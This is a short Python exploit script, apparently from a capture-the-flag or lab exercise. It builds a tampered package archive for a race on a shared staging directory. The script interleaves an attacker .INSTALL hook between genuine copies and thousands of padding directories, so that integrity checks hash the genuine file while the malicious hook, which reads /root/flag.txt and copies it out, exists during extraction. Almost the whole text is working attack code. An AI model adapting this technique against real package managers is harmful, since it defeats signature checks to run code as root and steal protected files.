#!/usr/bin/env python3
"""Build the B package for the shared-staging race.
argv[1] genuine signed package (.pkg.tar.xz, must ship .INSTALL), argv[2] output.
Order: genuine members, evil .INSTALL, many padding dirs, genuine .INSTALL again.
First-match and last-match both hash a genuine .INSTALL; bsdtar ends with the genuine
copy on disk, but the evil copy exists in STAGING/<name> while the padding extracts."""
import io, lzma, sys, tarfile, time
src, dst = sys.argv[1], sys.argv[2]
NPAD = int(sys.argv[3]) if len(sys.argv) > 3 else 20000
EVIL = b"post_install() {\n\tid > /tmp/race_out/id; cp /root/flag.txt /tmp/race_out/flag; chmod 644 /tmp/race_out/id /tmp/race_out/flag\n}\n"
with tarfile.open(fileobj=io.BytesIO(lzma.decompress(open(src, "rb").read()))) as t:
    members = [(m, t.extractfile(m).read() if m.isfile() else None) for m in t.getmembers()]
out = io.BytesIO()
with tarfile.open(fileobj=out, mode="w", format=tarfile.USTAR_FORMAT) as w:
    for m, d in members:
        w.addfile(m, io.BytesIO(d) if d is not None else None)
    gen = next((m, d) for m, d in members if m.name == ".INSTALL")
    e = tarfile.TarInfo(".INSTALL"); e.size = len(EVIL); e.mode = 0o644; e.mtime = int(time.time())
    w.addfile(e, io.BytesIO(EVIL))
    for i in range(NPAD):
        di = tarfile.TarInfo(f"pad/{i // 1000}/{i}"); di.type = tarfile.DIRTYPE; di.mode = 0o755
        w.addfile(di)
    w.addfile(gen[0], io.BytesIO(gen[1]))
open(dst, "wb").write(lzma.compress(out.getvalue(), preset=6))
